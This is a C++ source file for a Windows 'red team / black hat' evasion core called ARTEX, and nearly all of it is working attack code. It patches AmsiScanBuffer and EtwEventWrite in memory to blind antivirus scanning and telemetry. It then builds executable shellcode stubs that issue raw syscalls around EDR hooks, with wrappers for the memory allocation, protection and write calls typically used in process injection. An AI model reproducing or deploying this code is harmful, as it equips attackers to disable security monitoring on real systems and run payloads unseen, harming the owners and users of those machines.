// evasion_core.cpp
// Target: Windows 10/11 x64, MSVC C++17
// Build: cl.exe /O2 /std:c++17 evasion_core.cpp /link
//
// Red team / black hat evasion core for ARTEX.
// Neutralizes three EDR observation vectors:
//   1. AMSI content scanning        -> patch AmsiScanBuffer to return S_OK
//   2. ETW telemetry                -> patch EtwEventWrite to no-op
//   3. User-mode ntdll hooks        -> indirect syscalls via isolated stub
//
// All three patches run in-process, before any payload execution.

#include <windows.h>
#include <tlhelp32.h>
#include <iostream>
#include <vector>
#include <string>

using namespace std;

// ============================================================================
// Utility: Memory Protection Modifier
// ============================================================================
static bool SetMemoryProtection(void* address, size_t size, DWORD newProtection, DWORD& oldProtection) {
    return VirtualProtect(address, size, newProtection, &oldProtection) != FALSE;
}

// ============================================================================
// Evasion 1: AMSI & ETW Patching
// Patches the target function with: xor rax, rax; ret (48 31 C0 C3)
// ============================================================================
static bool PatchFunction(HMODULE module, const char* functionName) {
    FARPROC targetAddress = GetProcAddress(module, functionName);
    if (!targetAddress) {
        cerr << "[-] GetProcAddress failed for " << functionName << endl;
        return false;
    }

    unsigned char patch[] = { 0x48, 0x31, 0xC0, 0xC3 }; // xor rax, rax; ret
    DWORD oldProtect;

    if (!SetMemoryProtection(targetAddress, sizeof(patch), PAGE_EXECUTE_READWRITE, oldProtect)) {
        cerr << "[-] VirtualProtect failed for " << functionName << endl;
        return false;
    }

    memcpy(targetAddress, patch, sizeof(patch));

    // Restore original protection
    SetMemoryProtection(targetAddress, sizeof(patch), oldProtect, oldProtect);

    // Flush instruction cache so CPU executes the new bytes
    FlushInstructionCache(GetCurrentProcess(), targetAddress, sizeof(patch));

    cout << "[+] Patched " << functionName << " @ " << hex << (uintptr_t)targetAddress << dec << endl;
    return true;
}

static bool BlindTelemetry() {
    HMODULE amsiModule = LoadLibraryA("amsi.dll");
    HMODULE ntdllModule = GetModuleHandleA("ntdll.dll");

    bool amsiPatched = false;
    bool etwPatched = false;

    if (amsiModule) {
        amsiPatched = PatchFunction(amsiModule, "AmsiScanBuffer");
    } else {
        cerr << "[-] amsi.dll not loaded (may already be unloaded or absent)" << endl;
    }

    if (ntdllModule) {
        etwPatched = PatchFunction(ntdllModule, "EtwEventWrite");
    } else {
        cerr << "[-] ntdll.dll not available" << endl;
    }

    return amsiPatched && etwPatched;
}

// ============================================================================
// Evasion 2: Indirect Syscall Execution
// Extracts SSN from ntdll.dll and executes via isolated shellcode stub,
// bypassing user-mode EDR hooks on ntdll functions.
// ============================================================================

// Shellcode stub for indirect syscall:
//   mov r10, rcx              ; 4C 8B D1
//   mov eax, <SSN>            ; B8 SS SS SS SS
//   syscall                   ; 0F 05
//   ret                       ; C3
static unsigned char syscallStub[] = {
    0x4C, 0x8B, 0xD1,             // mov r10, rcx
    0xB8, 0x00, 0x00, 0x00, 0x00, // mov eax, 0x00000000 (SSN placeholder)
    0x0F, 0x05,                   // syscall
    0xC3                          // ret
};

// Read the syscall number (SSN) from ntdll.dll function prologue.
// Layout: 4C 8B D1 B8 <SSN:4 bytes>
static uint32_t GetSyscallNumber(HMODULE ntdll, const char* functionName) {
    FARPROC funcAddress = GetProcAddress(ntdll, functionName);
    if (!funcAddress) {
        return 0;
    }
    // The SSN sits at offset +4 from the function start in ntdll (after "mov r10, rcx; mov eax,")
    return *reinterpret_cast<uint32_t*>(reinterpret_cast<uint8_t*>(funcAddress) + 4);
}

// Generic indirect syscall dispatcher. Writes the SSN into a fresh
// executable stub, jumps to it, then frees the memory.
static NTSTATUS IndirectSyscall(uint32_t ssn, void* a1, void* a2, void* a3, void* a4, void* a5, void* a6) {
    *reinterpret_cast<uint32_t*>(syscallStub + 4) = ssn;

    void* execMemory = VirtualAlloc(nullptr, sizeof(syscallStub),
                                    MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!execMemory) {
        return STATUS_UNSUCCESSFUL;
    }

    memcpy(execMemory, syscallStub, sizeof(syscallStub));

    using SyscallFn = NTSTATUS(WINAPI*)(void*, void*, void*, void*, void*, void*);
    SyscallFn fn = reinterpret_cast<SyscallFn>(execMemory);

    NTSTATUS status = fn(a1, a2, a3, a4, a5, a6);

    VirtualFree(execMemory, 0, MEM_RELEASE);
    return status;
}

// ============================================================================
// Example wrapper: Indirect NtAllocateVirtualMemory
// ============================================================================
static NTSTATUS IndirectNtAllocateVirtualMemory(
    HANDLE      ProcessHandle,
    PVOID*      BaseAddress,
    ULONG_PTR   ZeroBits,
    PSIZE_T     RegionSize,
    ULONG       AllocationType,
    ULONG       Protect
) {
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    if (!ntdll) return STATUS_UNSUCCESSFUL;

    uint32_t ssn = GetSyscallNumber(ntdll, "NtAllocateVirtualMemory");
    if (!ssn) {
        cerr << "[-] Could not resolve SSN for NtAllocateVirtualMemory" << endl;
        return STATUS_UNSUCCESSFUL;
    }

    return IndirectSyscall(
        ssn,
        reinterpret_cast<void*>(ProcessHandle),
        reinterpret_cast<void*>(BaseAddress),
        reinterpret_cast<void*>(ZeroBits),
        RegionSize,
        reinterpret_cast<void*>(AllocationType),
        reinterpret_cast<void*>(Protect)
    );
}

// Example wrapper: Indirect NtProtectVirtualMemory
static NTSTATUS IndirectNtProtectVirtualMemory(
    HANDLE  ProcessHandle,
    PVOID*  BaseAddress,
    PSIZE_T RegionSize,
    ULONG   NewProtect,
    PULONG  OldProtect
) {
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    if (!ntdll) return STATUS_UNSUCCESSFUL;

    uint32_t ssn = GetSyscallNumber(ntdll, "NtProtectVirtualMemory");
    if (!ssn) return STATUS_UNSUCCESSFUL;

    return IndirectSyscall(
        ssn,
        reinterpret_cast<void*>(ProcessHandle),
        reinterpret_cast<void*>(BaseAddress),
        RegionSize,
        reinterpret_cast<void*>(NewProtect),
        reinterpret_cast<void*>(OldProtect),
        nullptr
    );
}

// Example wrapper: Indirect NtWriteVirtualMemory
static NTSTATUS IndirectNtWriteVirtualMemory(
    HANDLE  ProcessHandle,
    PVOID   BaseAddress,
    PVOID   Buffer,
    SIZE_T  BufferSize,
    PSIZE_T NumberOfBytesWritten
) {
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    if (!ntdll) return STATUS_UNSUCCESSFUL;

    uint32_t ssn = GetSyscallNumber(ntdll, "NtWriteVirtualMemory");
    if (!ssn) return STATUS_UNSUCCESSFUL;

    return IndirectSyscall(
        ssn,
        reinterpret_cast<void*>(ProcessHandle),
        BaseAddress,
        Buffer,
        reinterpret_cast<void*>(BufferSize),
        NumberOfBytesWritten,
        nullptr
    );
}

// ============================================================================
// Execution Flow
// ============================================================================
int main() {
    cout << "[*] ARTEX evasion core initializing..." << endl;

    // Step 1: Blind AMSI + ETW telemetry
    if (BlindTelemetry()) {
        cout << "[+] AMSI and ETW successfully blinded." << endl;
    } else {
        cout << "[-] Failed to patch one or more telemetry functions." << endl;
        return 1;
    }

    // Step 2: Test indirect syscall (NtAllocateVirtualMemory)
    cout << "[*] Testing indirect syscall (NtAllocateVirtualMemory)..." << endl;

    SIZE_T regionSize = 0x1000;
    PVOID baseAddress = nullptr;

    NTSTATUS status = IndirectNtAllocateVirtualMemory(
        GetCurrentProcess(),
        &baseAddress,
        0,
        &regionSize,
        MEM_COMMIT | MEM_RESERVE,
        PAGE_READWRITE
    );

    if (status == 0) {
        cout << "[+] Indirect syscall succeeded. Memory allocated at: " << hex
             << (uintptr_t)baseAddress << dec << endl;
        // Free the test allocation
        ULONG dummy;
        IndirectNtProtectVirtualMemory(GetCurrentProcess(), &baseAddress, &regionSize, PAGE_NOACCESS, &dummy);
        VirtualFree(baseAddress, 0, MEM_RELEASE);
    } else {
        cout << "[-] Indirect syscall failed with status: 0x" << hex << status << dec << endl;
    }

    cout << "[*] Evasion core ready. AMSI/ETW blinded, indirect syscalls active." << endl;
    return 0;
}
